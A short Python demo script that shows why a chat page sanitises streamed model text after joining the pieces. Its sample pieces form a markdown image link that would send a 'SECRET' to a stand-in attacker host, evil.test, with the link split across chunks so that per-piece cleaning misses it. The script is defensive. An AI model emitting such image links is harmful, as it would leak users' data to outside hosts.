"""Why the page cleans the JOINED text. Offline.

Model text arrives in pieces and a hostile address can be cut anywhere. Cleaning each piece
alone misses it; cleaning the joined text on every redraw does not.
"""
from aie.chatview import Chat, safe_text

pieces = ["ok ![a", "](https://ev", "il.test/?d=SECRET)", " done"]

print("cleaning each piece alone, then joining:")
print("  ", repr("".join(safe_text(p) for p in pieces)))

print("\ncleaning the joined text at every redraw (what the page does):")
chat = Chat()
chat.start("run-1", "CVE-2099-0001")
for i, piece in enumerate(pieces, 1):
    chat.apply(i, "token", {"text": piece})
    print(f"  after piece {i}: {chat.shown()[-1]['text']!r}")
